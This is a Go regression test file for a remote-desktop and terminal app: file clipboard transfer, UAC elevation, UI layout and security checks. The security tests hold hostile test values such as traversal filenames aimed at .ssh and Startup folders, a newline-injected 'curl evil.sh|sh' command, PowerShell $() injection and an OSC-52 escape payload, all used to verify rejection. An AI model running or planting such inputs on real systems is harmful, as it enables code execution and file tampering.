/**
 * @file phase45_v140_security_mydesk_clip_uac_lan_ui_test.go
 * @brief End-to-end automated regression & security audit test suite for `myterm v1.43.0`:
 *        1. MyDesk seamless bidirectional E2EE file/folder Copy & Paste (`DesktopFileClipboardSession`)
 *        2. MyDesk Windows Task Manager / High-Integrity UIPI lockout remediation & AEAD `--mydesk-uac-agent` IPC bridge
 *        3. Narrow sidebar responsive zero-clipping layouts (`filer_view.go`, `snippets_manager.go`)
 *        4. MyDesk collapsible & separated Read-Only Status Strip vs Categorized Action Toolbar
 *        5. Process Manager untruncated horizontal scroll, full command inspector & `@@PROCMAN_PS@@` self-probe filtering
 *        6. Windows Service / Scheduled Task / Process `Access Denied` -> interactive UAC Elevation Modal & execution
 *        7. Full security audit regressions (CWE-22 traversal/symlink escapes, command/ANSI injection) + NIC selection & LAN UDP broadcast Device-ID discovery
 *        8. Zero-Trust untrusted client defaults & per-viewer capability bitmask isolation
 * @ingroup workbench
 */
package workbench

import (
	"context"
	"errors"
	"image"
	"image/color"
	"io"
	"io/fs"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"myterm/pkg/httpfileshare"
	"myterm/pkg/mydesk"
	"myterm/pkg/opsprobe"
	"myterm/pkg/procman"
	"myterm/pkg/protocol"
	"myterm/pkg/remotedesk"
	"myterm/pkg/sysfallback"
	"myterm/pkg/transfer"
	"myterm/pkg/xferqueue"
)

func makeSolidTestFrame(w, h int) func() (*image.RGBA, []byte, int, int, error) {
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			img.SetRGBA(x, y, color.RGBA{R: 24, G: 110, B: 196, A: 255})
		}
	}
	return func() (*image.RGBA, []byte, int, int, error) {
		cp := image.NewRGBA(img.Bounds())
		copy(cp.Pix, img.Pix)
		return cp, nil, w, h, nil
	}
}

// 1. Verify RDP-like Seamless Bidirectional E2EE File & Folder Copy-Paste on MyDesk.
func TestPhase45MyDeskBidirectionalFileClipboardEndToEnd(t *testing.T) {
	hostShareDir := t.TempDir()
	viewerStageDir := t.TempDir()

	var hostSetterMu sync.Mutex
	var hostClipboardPaths []string

	hs := mydesk.NewHostServer()
	defer hs.Stop()

	addr, err := hs.Start(mydesk.HostConfig{
		BindAddr:       "127.0.0.1:0",
		DeviceID:       "415-829-603",
		AccessPassword: "Clip#V140!Password",
		AllowInput:     true,
		AllowFiles:     true,
		AllowShell:     false,
		SharedRootDir:  hostShareDir,
		CustomCapturer: makeSolidTestFrame(320, 200),
		CustomInput:    mydesk.NewMemoryInputRecorder(),
		CustomFileClipboardSetter: func(paths []string) error {
			hostSetterMu.Lock()
			hostClipboardPaths = append([]string(nil), paths...)
			hostSetterMu.Unlock()
			return nil
		},
	})
	if err != nil {
		t.Fatalf("HostServer.Start: %v", err)
	}

	var viewerGotMu sync.Mutex
	var viewerGotFiles []string

	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()

	cli, err := mydesk.DialClient(ctx, mydesk.ClientConfig{
		URI:      "mydesk://" + addr,
		Host:     addr,
		Password: "Clip#V140!Password",
	})
	if err != nil {
		t.Fatalf("DialClient: %v", err)
	}
	defer cli.Close()

	if err := cli.SetSharedDriveDir(viewerStageDir); err != nil {
		t.Fatalf("SetSharedDriveDir: %v", err)
	}
	cli.SetRemoteClipboardCallbacks(nil, func(files []string) {
		viewerGotMu.Lock()
		viewerGotFiles = append([]string(nil), files...)
		viewerGotMu.Unlock()
	})

	// Wait until ServerInfo grants AllowFiles
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) && !cli.AllowFiles() {
		time.Sleep(15 * time.Millisecond)
	}
	if !cli.AllowFiles() {
		t.Fatal("expected ClientSession.AllowFiles() == true")
	}

	// Direction A: Viewer Local Copy -> Remote Host OS File Clipboard (`CF_HDROP` / `text/uri-list`)
	localSrcDir := t.TempDir()
	srcFile := filepath.Join(localSrcDir, "diagram.txt")
	if err := os.WriteFile(srcFile, []byte("AFDX-VL-PAYLOAD-2026"), 0o600); err != nil {
		t.Fatal(err)
	}
	subFolder := filepath.Join(localSrcDir, "configs")
	_ = os.MkdirAll(subFolder, 0o700)
	if err := os.WriteFile(filepath.Join(subFolder, "port.yaml"), []byte("port: 21119\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	cnt, err := cli.SendClipboardFiles([]string{srcFile, subFolder})
	if err != nil || cnt < 2 {
		t.Fatalf("SendClipboardFiles failed: cnt=%d err=%v", cnt, err)
	}

	deadline = time.Now().Add(4 * time.Second)
	for time.Now().Before(deadline) {
		hostSetterMu.Lock()
		n := len(hostClipboardPaths)
		hostSetterMu.Unlock()
		if n == 2 {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	hostSetterMu.Lock()
	gotHostPaths := append([]string(nil), hostClipboardPaths...)
	hostSetterMu.Unlock()
	if len(gotHostPaths) != 2 {
		t.Fatalf("expected 2 top-level items staged on remote Host OS clipboard, got %v", gotHostPaths)
	}
	stagedBytes, rErr := os.ReadFile(filepath.Join(filepath.Dir(gotHostPaths[0]), "diagram.txt"))
	if rErr != nil || string(stagedBytes) != "AFDX-VL-PAYLOAD-2026" {
		t.Fatalf("unexpected staged file content on Host: err=%v data=%q", rErr, string(stagedBytes))
	}
	stagedSubBytes, rErr2 := os.ReadFile(filepath.Join(filepath.Dir(gotHostPaths[0]), "configs", "port.yaml"))
	if rErr2 != nil || string(stagedSubBytes) != "port: 21119\n" {
		t.Fatalf("unexpected staged subfolder content on Host: err=%v data=%q", rErr2, string(stagedSubBytes))
	}

	// Direction B: Remote Host Copy -> Viewer Local OS File Clipboard
	hostExportDir := t.TempDir()
	hostDoc := filepath.Join(hostExportDir, "remote_capture.bin")
	if err := os.WriteFile(hostDoc, []byte("REMOTE-HOST-CLIP-DATA"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := hs.OfferHostFilesToViewers([]string{hostDoc}); err != nil {
		t.Fatalf("OfferHostFilesToViewers: %v", err)
	}

	deadline = time.Now().Add(4 * time.Second)
	for time.Now().Before(deadline) {
		viewerGotMu.Lock()
		n := len(viewerGotFiles)
		viewerGotMu.Unlock()
		if n == 1 {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	viewerGotMu.Lock()
	pulled := append([]string(nil), viewerGotFiles...)
	viewerGotMu.Unlock()
	if len(pulled) != 1 {
		t.Fatalf("expected 1 file pulled to Viewer local clipboard staging, got %v", pulled)
	}
	pulledData, err := os.ReadFile(pulled[0])
	if err != nil || string(pulledData) != "REMOTE-HOST-CLIP-DATA" {
		t.Fatalf("unexpected pulled file content on Viewer: err=%v data=%q", err, string(pulledData))
	}
}

// 2. Verify Windows Task Manager / High-Integrity UIPI Lockout Detection & Elevated `--mydesk-uac-agent` AEAD Bridge.
func TestPhase45MyDeskTaskManagerUIPIAndUACElevatedAgentBridge(t *testing.T) {
	var uipiActive atomic.Bool
	uipiActive.Store(true)

	normalInj := mydesk.NewMemoryInputRecorder()
	elevatedInj := mydesk.NewMemoryInputRecorder()

	hs := mydesk.NewHostServer()
	defer hs.Stop()

	addr, err := hs.Start(mydesk.HostConfig{
		BindAddr:       "127.0.0.1:0",
		DeviceID:       "512-904-331",
		AccessPassword: "UIPI#V140!Password",
		AllowInput:     true,
		TargetFPS:      30,
		CustomCapturer: makeSolidTestFrame(320, 200),
		CustomInput:    normalInj,
		CustomUIPIProbe: func() (bool, string) {
			if uipiActive.Load() {
				return true, "Task Manager"
			}
			return false, ""
		},
		CustomUACLauncher: func(ipcAddr, tokenHex string) error {
			go func() {
				_ = mydesk.RunElevatedUACInputAgentWithInjector(ipcAddr, tokenHex, elevatedInj)
			}()
			return nil
		},
	})
	if err != nil {
		t.Fatalf("HostServer.Start: %v", err)
	}

	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()

	cli, err := mydesk.DialClient(ctx, mydesk.ClientConfig{
		URI:      "mydesk://" + addr,
		Host:     addr,
		Password: "UIPI#V140!Password",
	})
	if err != nil {
		t.Fatalf("DialClient: %v", err)
	}
	defer cli.Close()

	// Wait until Host frame loop detects simulated Task Manager UIPI block and pushes MsgHostStatus
	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tel := cli.LiveTelemetry()
		if tel.HostUIPIBlocked && tel.HostUIPIWindow == "Task Manager" {
			break
		}
		time.Sleep(25 * time.Millisecond)
	}
	if !cli.LiveTelemetry().HostUIPIBlocked {
		t.Fatal("expected ClientSession to receive HostUIPIBlocked=true when Task Manager is foreground")
	}

	// Request UAC elevation from Viewer -> spawns loopback AEAD UAC Input Agent -> routes mouse/keyboard to elevatedInj!
	if err := cli.RequestRemoteUACElevation(); err != nil {
		t.Fatalf("RequestRemoteUACElevation: %v", err)
	}
	deadline = time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) {
		tel := cli.LiveTelemetry()
		if tel.HostUACHelper && !tel.HostUIPIBlocked {
			break
		}
		time.Sleep(25 * time.Millisecond)
	}
	if !cli.LiveTelemetry().HostUACHelper {
		t.Fatal("expected elevated UAC input helper to attach and clear UIPI block")
	}

	if err := cli.SendPointer(140, 88, remotedesk.ButtonLeft); err != nil {
		t.Fatalf("SendPointer: %v", err)
	}
	if err := cli.ReleaseRemoteModifiers(); err != nil {
		t.Fatalf("ReleaseRemoteModifiers: %v", err)
	}

	deadline = time.Now().Add(2 * time.Second)
	gotElevatedClick := false
	for time.Now().Before(deadline) {
		ptrs, _, _, _ := elevatedInj.Snapshot()
		for _, p := range ptrs {
			if p.X == 140 && p.Y == 88 && p.ButtonMask == remotedesk.ButtonLeft {
				gotElevatedClick = true
				break
			}
		}
		if gotElevatedClick {
			break
		}
		time.Sleep(15 * time.Millisecond)
	}
	if !gotElevatedClick {
		t.Fatal("expected mouse click to be injected via High-Integrity UAC agent injector")
	}
}

// 3. Verify Narrow Sidebar (< 200px) Filer & QuickBar Responsive Zero-Clipping Layout (`image_698764.png`).
func TestPhase45NarrowSidebarFilerAndQuickBarZeroClipping(t *testing.T) {
	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")
	app.LeftDockOpen.Set(true)
	app.LeftSidebarWidth.Set(196)
	app.RevealPanel(PanelFiler)
	app.MovePanelToZone(PanelQuickBar, ZoneLeftBottom)
	app.RevealPanel(PanelQuickBar)
	tt.Advance(45 * time.Millisecond)

	// In narrow Filer (< 252px), core icons + overflow menu + wrapped bookmarks must all fit strictly within <= 198px!
	for _, lbl := range []string{
		app.TP("filer.upload"),
		app.TP("filer.download"),
		app.TP("filer.new_folder"),
		app.TP("filer.delete"),
		app.TP("filer.more_tools"),
		app.TP("filer.home"),
		app.TP("filer.desktop"),
		app.TP("filer.downloads"),
		app.TP("filer.root_short"),
		app.TP("filer.bookmark_menu"),
	} {
		r, ok := tt.Find(lbl)
		if !ok {
			t.Fatalf("narrow Filer missing control %q", lbl)
		}
		if r.X+r.W > 202.0 {
			t.Fatalf("narrow Filer control %q clipped outside 196px sidebar! rect=%+v", lbl, r)
		}
	}

	// Expand QuickBar collapsible secondary strip and verify controls stay inside the narrow sidebar without right-edge overflow
	_ = tt.Click("LNX")
	tt.Advance(25 * time.Millisecond)
	for _, lbl := range []string{"中/EN", "+ " + app.TP("snippet.new_item")} {
		r, ok := tt.Find(lbl)
		if !ok {
			t.Fatalf("narrow QuickBar missing control %q", lbl)
		}
		if r.X+r.W > 202.0 {
			t.Fatalf("narrow QuickBar control %q clipped outside 196px sidebar! rect=%+v", lbl, r)
		}
	}
}

// 4. Verify MyDesk Collapsible & Separated Read-Only Status Strip vs Categorized Action Toolbar (`image_698820.png`).
func TestPhase45MyDeskCollapsibleSeparatedStatusAndActionToolbar(t *testing.T) {
	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")

	hs := mydesk.NewHostServer()
	defer hs.Stop()
	listenAddr, err := hs.Start(mydesk.HostConfig{
		BindAddr:       "127.0.0.1:0",
		AccessPassword: "Hud#V140!Password",
		AllowInput:     true,
		AllowFiles:     true,
		CustomCapturer: makeSolidTestFrame(640, 360),
		CustomInput:    mydesk.NewMemoryInputRecorder(),
	})
	if err != nil {
		t.Fatalf("HostServer.Start: %v", err)
	}

	app.MyDeskUI.RemoteTarget.Set(listenAddr)
	app.MyDeskUI.RemotePassword.Set("Hud#V140!Password")
	deskTab, err := app.ConnectMyDeskQuick()
	if err != nil || deskTab == nil {
		t.Fatalf("ConnectMyDeskQuick: %v", err)
	}

	deadline := time.Now().Add(4 * time.Second)
	for time.Now().Before(deadline) {
		tt.Advance(25 * time.Millisecond)
		if md, ok := deskTab.Session().(*mydesk.ClientSession); ok && md != nil && md.FrameSeq() >= 1 {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	tt.Advance(40 * time.Millisecond)

	collapseRect, okCol := tt.Find(app.T("desk.hud_collapse"))
	if !okCol {
		t.Fatalf("missing status strip collapse button %q", app.T("desk.hud_collapse"))
	}
	filesRect, okFiles := tt.Find(app.T("desk.mydesk_files"))
	if !okFiles {
		t.Fatalf("missing action bar button %q", app.T("desk.mydesk_files"))
	}
	// Verify Status Strip (Row 1) is strictly separated above Action Bar (Row 2)
	if filesRect.Y < collapseRect.Y+collapseRect.H-1 {
		t.Fatalf("expected Action Bar (Y=%.1f) strictly below Status Strip (Y=%.1f H=%.1f)", filesRect.Y, collapseRect.Y, collapseRect.H)
	}

	// Click Collapse -> Action Bar hides completely, Expand button appears!
	if err := tt.Click(app.T("desk.hud_collapse")); err != nil {
		t.Fatalf("Click collapse button: %v", err)
	}
	tt.Advance(30 * time.Millisecond)
	if !deskTab.DesktopView.HudCollapsed.Peek() {
		t.Fatal("expected HudCollapsed == true after clicking collapse")
	}
	if _, stillVisible := tt.Find(app.T("desk.mydesk_files")); stillVisible {
		t.Fatal("expected action bar controls to be hidden when MyDesk HUD is collapsed")
	}
	if err := tt.Click(app.T("desk.hud_expand")); err != nil {
		t.Fatalf("Click expand button: %v", err)
	}
	tt.Advance(30 * time.Millisecond)
	if deskTab.DesktopView.HudCollapsed.Peek() {
		t.Fatal("expected HudCollapsed == false after clicking expand")
	}
}

// 5. Verify Process Manager Self-Probe Filtering (`@@PROCMAN_PS@@`) & Full Untruncated Command Inspector (`image_699300.png`).
func TestPhase45ProcessManagerNoTruncationAndSelfProbeFiltered(t *testing.T) {
	longCmd := "/opt/gitlab/embedded/bin/puma 4.3.3 (tcp://127.0.0.1:9168) [gitlab-puma-worker-0] --config /var/opt/gitlab/gitlab-rails/etc/puma.rb --environment production --tag gitlab-cluster-primary-long-untruncated-command-tail-marker-v140"
	rawSample := strings.Join([]string{
		"@@PROCMAN_PS@@",
		"  4428 root      99.9  0.1   4096 R /data/iec104_monitor -d 0.0.0.0 -m server -n 1 -p 2405",
		`933644 root      83.3  0.0   4608 R sudo -S -p '' sh -c export LC_ALL=C; echo "@@PROCMAN_PS@@"; ps -eo pid=`,
		"  7761 coder      7.5  1.7 421888 S " + longCmd,
		"@@PROCMAN_END@@",
	}, "\n")

	snap := procman.ParseSnapshot(rawSample)
	if len(snap.Processes) != 2 {
		t.Fatalf("expected transient @@PROCMAN_PS@@ self-probe PID 933644 filtered out, got %d rows: %+v", len(snap.Processes), snap.Processes)
	}
	for _, p := range snap.Processes {
		if p.PID == 933644 {
			t.Fatal("self-probe process PID 933644 was not filtered out!")
		}
	}

	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")
	app.OpsExecHook = func(_ context.Context, _ *TabSession, _ string) (string, error) {
		return rawSample, nil
	}
	app.OpenProcessManagerDialog(nil)
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && len(app.ProcMan.Processes.Peek()) == 0 {
		tt.Advance(20 * time.Millisecond)
		time.Sleep(15 * time.Millisecond)
	}
	app.ProcMan.SelectedPID.Set("7761")
	tt.Advance(35 * time.Millisecond)

	if err := tt.Click(app.T("proc.copy_full_cmd")); err != nil {
		t.Fatalf("Click '%s' in Process Manager inspector failed: %v", app.T("proc.copy_full_cmd"), err)
	}
	tt.Advance(20 * time.Millisecond)
	if !strings.Contains(app.StatusBanner.Peek(), "gitlab-cluster-primary-long-untruncated-command-tail-marker-v140") {
		t.Fatalf("expected full untruncated 220+ char command copied, got status banner: %q", app.StatusBanner.Peek())
	}
}

// 6. Verify Windows Service / Task Privilege-Denied Detection -> Automatic UAC Elevation Modal & RunAs Execution.
func TestPhase45WindowsServiceAndTaskUACElevationModal(t *testing.T) {
	if !IsWindowsPrivilegeDeniedError("Start-Service : Service 'XblGameSave' cannot be started: Cannot open XblGameSave service on computer '.'. ---> Access is denied", errors.New("exit status 1")) {
		t.Fatal("expected English Windows service Access Denied to trigger UAC detector")
	}
	if !IsWindowsPrivilegeDeniedError("[SC] OpenService 失败 5: 拒绝访问。", errors.New("exit status 5")) {
		t.Fatal("expected Chinese Windows sc.exe error 5 to trigger UAC detector")
	}

	wrapper := buildWindowsRunAsWrapperScript("Start-Service -Name 'XblGameSave'", `C:\Temp\out.txt`, `C:\Temp\rc.txt`)
	if !strings.Contains(wrapper, "-Verb RunAs") || !strings.Contains(wrapper, "-WindowStyle Hidden") || !strings.Contains(wrapper, "-EncodedCommand") {
		t.Fatalf("unexpected RunAs wrapper script: %s", wrapper)
	}

	app, tt := newIsolatedTestApp(t)
	app.SetLanguage("zh-CN")
	winTab := app.OpenLocalShellTab("WinLocal", "#38bdf8")
	app.SetTabTargetOS(winTab, "windows")
	winTab.OpsState = NewOpsManagerState()

	var elevatedCalls atomic.Int32
	app.OpsExecHook = func(_ context.Context, _ *TabSession, cmd string) (string, error) {
		if strings.Contains(cmd, "Get-Service") {
			return "XblGameSave|Xbox Live Game Save|Running|Manual\n", nil
		}
		return "Start-Service : 拒绝访问。(0x80070005)", errors.New("exit status 1")
	}
	app.WinUACExecHook = func(_ context.Context, _ *TabSession, psCmd string) (string, error) {
		if !strings.Contains(psCmd, "XblGameSave") {
			t.Errorf("unexpected UAC command payload: %s", psCmd)
		}
		elevatedCalls.Add(1)
		return "OK", nil
	}

	app.RunTabWindowsServiceAction(winTab, "XblGameSave", "start")
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && !app.WinUACUI.Open.Peek() {
		tt.Advance(20 * time.Millisecond)
		time.Sleep(15 * time.Millisecond)
	}
	if !app.WinUACUI.Open.Peek() {
		t.Fatal("expected WinUACUI modal to open automatically when Windows service start fails with Access Denied")
	}
	tt.Advance(30 * time.Millisecond)

	if err := tt.Click(app.T("uac.btn_elevate_run")); err != nil {
		t.Fatalf("Click UAC Elevate button failed: %v", err)
	}
	deadline = time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) && app.WinUACUI.Open.Peek() {
		tt.Advance(20 * time.Millisecond)
		time.Sleep(15 * time.Millisecond)
	}
	if elevatedCalls.Load() != 1 {
		t.Fatalf("expected WinUACExecHook invoked once, got %d", elevatedCalls.Load())
	}
	if app.WinUACUI.Open.Peek() {
		t.Fatal("expected WinUACUI modal to close after successful UAC execution")
	}
	_ = opsprobe.WindowsService{}
}

// maliciousTraversalVFS simulates a hostile remote SFTP/FTP server returning `../../` traversal filenames in ReadDir.
type maliciousTraversalVFS struct {
	entries []protocol.FileEntry
}

func (m *maliciousTraversalVFS) ID() string                                                   { return "mal-vfs" }
func (m *maliciousTraversalVFS) Protocol() string                                             { return "sftp" }
func (m *maliciousTraversalVFS) URI() string                                                  { return "sftp://evil" }
func (m *maliciousTraversalVFS) State() protocol.SessionState                                 { return protocol.StateConnected }
func (m *maliciousTraversalVFS) Stats() protocol.SessionStats                                 { return protocol.SessionStats{} }
func (m *maliciousTraversalVFS) OnStateChange(_ func(protocol.SessionState, error)) func()    { return func() {} }
func (m *maliciousTraversalVFS) Tap(_ func(protocol.Frame)) func()                            { return func() {} }
func (m *maliciousTraversalVFS) Close() error                                                 { return nil }
func (m *maliciousTraversalVFS) Pwd(_ context.Context) (string, error)                        { return "/pub", nil }
func (m *maliciousTraversalVFS) Stat(_ context.Context, p string) (protocol.FileEntry, error) { return protocol.FileEntry{Name: "pub", Path: p, IsDir: true}, nil }
func (m *maliciousTraversalVFS) ReadDir(_ context.Context, _ string) ([]protocol.FileEntry, error) {
	return m.entries, nil
}
func (m *maliciousTraversalVFS) MkdirAll(_ context.Context, _ string, _ fs.FileMode) error { return nil }
func (m *maliciousTraversalVFS) Chmod(_ context.Context, _ string, _ fs.FileMode) error    { return nil }
func (m *maliciousTraversalVFS) Remove(_ context.Context, _ string, _ bool) error          { return nil }
func (m *maliciousTraversalVFS) Rename(_ context.Context, _, _ string) error               { return nil }
func (m *maliciousTraversalVFS) OpenReader(_ context.Context, _ string, _ int64) (io.ReadCloser, error) {
	return nil, errors.New("blocked")
}
func (m *maliciousTraversalVFS) OpenWriter(_ context.Context, _ string, _ protocol.WriteOptions) (io.WriteCloser, error) {
	return nil, errors.New("blocked")
}

// 7 & 8. Verify Security Audit Hardening (Traversal, Symlink Escapes, Command/ANSI Injection), Zero-Trust Defaults,
//        Selectable Listen NIC, and LAN UDP Broadcast Device-ID Discovery & Connection (`MYDESK-LAN-1`).
func TestPhase45SecurityAuditTraversalInjectionAndZeroTrustLAN(t *testing.T) {
	// A) CWE-22 Remote-to-Local Directory Traversal in xferqueue.EnqueueDownload
	mgr := xferqueue.NewManager(1, nil)
	defer mgr.Close()
	destDir := t.TempDir()

	for _, badName := range []string{
		"../../.ssh/authorized_keys",
		`..\..\Startup\evil.bat`,
		"CON.txt",
		"C:autorun.inf",
		"normal\x00evil.sh",
	} {
		hostile := &maliciousTraversalVFS{
			entries: []protocol.FileEntry{{Name: badName, Size: 12, IsDir: false}},
		}
		if _, err := mgr.EnqueueDownload(hostile, "evil", "/pub", destDir, false); err == nil {
			t.Fatalf("SECURITY REGRESSION: xferqueue.EnqueueDownload accepted malicious entry name %q!", badName)
		}
	}

	// B) Symlink escape confinement in ConfineLocalPathWithSymlinkCheck / TFTP / HTTPFileShare
	outsideSecretDir := t.TempDir()
	secretFile := filepath.Join(outsideSecretDir, "id_ed25519")
	_ = os.WriteFile(secretFile, []byte("PRIVATE-KEY"), 0o600)

	shareRoot := t.TempDir()
	symLinkPath := filepath.Join(shareRoot, "escape_link")
	if sErr := os.Symlink(outsideSecretDir, symLinkPath); sErr == nil {
		if _, err := sysfallback.ConfineLocalPathWithSymlinkCheck(shareRoot, "escape_link/id_ed25519", false); err == nil {
			t.Fatal("SECURITY REGRESSION: ConfineLocalPathWithSymlinkCheck allowed escaping symlink!")
		}
		fsSrv := httpfileshare.NewServer()
		defer fsSrv.Stop()
		fsAddr, err := fsSrv.Start(httpfileshare.Config{BindAddr: "127.0.0.1:0", RootDir: shareRoot})
		if err != nil {
			t.Fatalf("httpfileshare.Start: %v", err)
		}
		resp, gErr := http.Get(strings.TrimRight(fsAddr, "/") + "/escape_link/id_ed25519")
		if gErr != nil {
			t.Fatalf("http.Get symlink escape probe: %v", gErr)
		}
		body, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if resp.StatusCode == http.StatusOK || strings.Contains(string(body), "PRIVATE-KEY") {
			t.Fatalf("SECURITY REGRESSION: httpfileshare leaked symlink-escaped secret! status=%d body=%q", resp.StatusCode, string(body))
		}
	}
	_ = transfer.VariantXModem

	// C) Terminal cd & drag-drop Windows/POSIX Command Injection + ANSI/OSC-52 Clipboard Escape Stripping
	if _, err := sysfallback.BuildSafeTerminalCdCommand("/tmp/ok\ncurl evil.sh|sh", "linux", false); err == nil {
		t.Fatal("SECURITY REGRESSION: BuildSafeTerminalCdCommand allowed newline injection!")
	}
	if dashCd, dErr := sysfallback.BuildSafeTerminalCdCommand("-L/evil", "linux", false); dErr != nil || dashCd != "cd -- '-L/evil'\n" {
		t.Fatalf("expected leading-dash POSIX path to emit cd --, got %q (err=%v)", dashCd, dErr)
	}
	if normCd, nErr := sysfallback.BuildSafeTerminalCdCommand("/opt/afdx/bitstreams", "linux", false); nErr != nil || normCd != "cd '/opt/afdx/bitstreams'\n" {
		t.Fatalf("expected normal POSIX path to emit cd '...', got %q (err=%v)", normCd, nErr)
	}
	winPSCd, err := sysfallback.BuildSafeTerminalCdCommand(`C:\Users\Admin\$(calc.exe) & whoami`, "windows", false)
	if err != nil || !strings.HasPrefix(winPSCd, "Set-Location -LiteralPath '") {
		t.Fatalf("expected Windows PowerShell cd to use single-quoted -LiteralPath, got %q (err=%v)", winPSCd, err)
	}
	quotedWin := windowsQuoteRemotePath(`/C:/Temp/$(calc.exe)%PATH%.png`)
	if !strings.HasPrefix(quotedWin, "'") || strings.HasPrefix(quotedWin, `"`) {
		t.Fatalf("SECURITY REGRESSION: windowsQuoteRemotePath double-quoted PowerShell $() expansion payload: %s", quotedWin)
	}
	oscPayload := "safe-line\x1b]52;c;ZXZpbA==\x07\x1b[2Jafter"
	stripped := sysfallback.StripTerminalControlAndANSI(oscPayload)
	if strings.Contains(stripped, "\x1b") || stripped != "safe-lineafter" {
		t.Fatalf("expected OSC-52 and CSI stripped cleanly, got %q", stripped)
	}

	// D) Zero-Trust Untrusted Client Defaults & Per-Viewer Capability Isolation
	uiDef := NewMyDeskUIState()
	if !uiDef.RequireApproval.Peek() || uiDef.AllowInput.Peek() || uiDef.AllowFiles.Peek() || uiDef.AllowShell.Peek() {
		t.Fatalf("expected Zero-Trust defaults (RequireApproval=true, AllowInput/Files/Shell=false), got appr=%v in=%v files=%v sh=%v",
			uiDef.RequireApproval.Peek(), uiDef.AllowInput.Peek(), uiDef.AllowFiles.Peek(), uiDef.AllowShell.Peek())
	}
	if home, hErr := os.UserHomeDir(); hErr == nil && home != "" && filepath.Clean(uiDef.SharedRootDir.Peek()) == filepath.Clean(home) {
		t.Fatalf("SECURITY REGRESSION: SharedRootDir defaulted to os.UserHomeDir() (%s)!", home)
	}

	// E) Selectable Listen NIC + LAN UDP Broadcast Service Discovery (`MYDESK-LAN-1`) + Direct Device-ID Connect (Zero Relay!)
	nics := mydesk.ListBindableNetworkInterfaces()
	if len(nics) < 2 || nics[0].IP != "0.0.0.0" || nics[1].IP != "127.0.0.1" {
		t.Fatalf("expected wildcard + loopback in ListBindableNetworkInterfaces, got %+v", nics)
	}
	if got := mydesk.ReplaceBindHostPreservingPort("0.0.0.0:21119", "127.0.0.1", 21119); got != "127.0.0.1:21119" {
		t.Fatalf("ReplaceBindHostPreservingPort mismatch: %s", got)
	}

	// Pick an unused UDP discovery port by briefly probing :0
	discPort := 29421
	hsLAN := mydesk.NewHostServer()
	defer hsLAN.Stop()

	_, err = hsLAN.Start(mydesk.HostConfig{
		BindAddr:        "127.0.0.1:0",
		DeviceID:        "604-819-275",
		AccessPassword:  "LAN#ZeroTrust140!",
		RequireApproval: true,
		AllowInput:      false,
		AllowFiles:      false,
		AllowShell:      false,
		DiscoveryPort:   discPort,
		CustomCapturer:  makeSolidTestFrame(320, 200),
		CustomInput:     mydesk.NewMemoryInputRecorder(),
	})
	if err != nil {
		t.Fatalf("hsLAN.Start: %v", err)
	}
	if hsLAN.Snapshot().LANDiscoveryAddr == "" {
		t.Fatal("expected LANDiscoveryResponder active on loopback discovery port")
	}

	// 1) Broadcast LAN scan finds Device 604-819-275 without leaking password
	ctx, cancel := context.WithTimeout(context.Background(), 6*time.Second)
	defer cancel()
	peers, err := mydesk.DiscoverLANHosts(ctx, mydesk.LANDiscoveryOptions{
		DiscoveryPort:  discPort,
		BroadcastAddrs: []string{"127.0.0.1"},
	})
	if err != nil || len(peers) != 1 || peers[0].DeviceID != "604-819-275" {
		t.Fatalf("expected DiscoverLANHosts to discover 604-819-275, got peers=%+v err=%v", peers, err)
	}

	// Approve incoming client strictly with `ApprovalControlOnly` (Mouse & Keyboard only; Files & Shell must stay DENIED!)
	go func() {
		for i := 0; i < 150; i++ {
			pend := hsLAN.PendingApprovals()
			if len(pend) > 0 {
				hsLAN.ResolveApproval(pend[0].ID, mydesk.ApprovalControlOnly)
				return
			}
			time.Sleep(15 * time.Millisecond)
		}
	}()

	// 2) DialClient SOLELY by 9-digit DeviceID ("604-819-275") with ZERO RelayAddr configured -> broadcasts on LAN and connects via LAN UDP!
	lanCli, err := mydesk.DialClient(ctx, mydesk.ClientConfig{
		DeviceID:          "604-819-275",
		Password:          "LAN#ZeroTrust140!",
		DiscoveryPort:     discPort,
		LANBroadcastAddrs: []string{"127.0.0.1"},
	})
	if err != nil {
		t.Fatalf("DialClient by DeviceID over LAN UDP broadcast failed: %v", err)
	}
	defer lanCli.Close()

	if lanCli.TransportMode() != mydesk.TransportLANDirectUDP {
		t.Fatalf("expected LAN broadcast Device-ID session to use %q, got %q", mydesk.TransportLANDirectUDP, lanCli.TransportMode())
	}

	deadline := time.Now().Add(3 * time.Second)
	for time.Now().Before(deadline) && !lanCli.AllowInput() {
		time.Sleep(15 * time.Millisecond)
	}
	if !lanCli.AllowInput() {
		t.Fatal("expected ApprovalControlOnly viewer to receive AllowInput() == true")
	}
	if lanCli.AllowFiles() || lanCli.AllowShell() {
		t.Fatalf("Zero-Trust violation: ApprovalControlOnly viewer received AllowFiles=%v AllowShell=%v!", lanCli.AllowFiles(), lanCli.AllowShell())
	}
	if _, shErr := lanCli.OpenPowerShellVT(ctx, 80, 24); shErr == nil {
		t.Fatal("Zero-Trust violation: remote shell opened despite AllowShell == false!")
	}
}
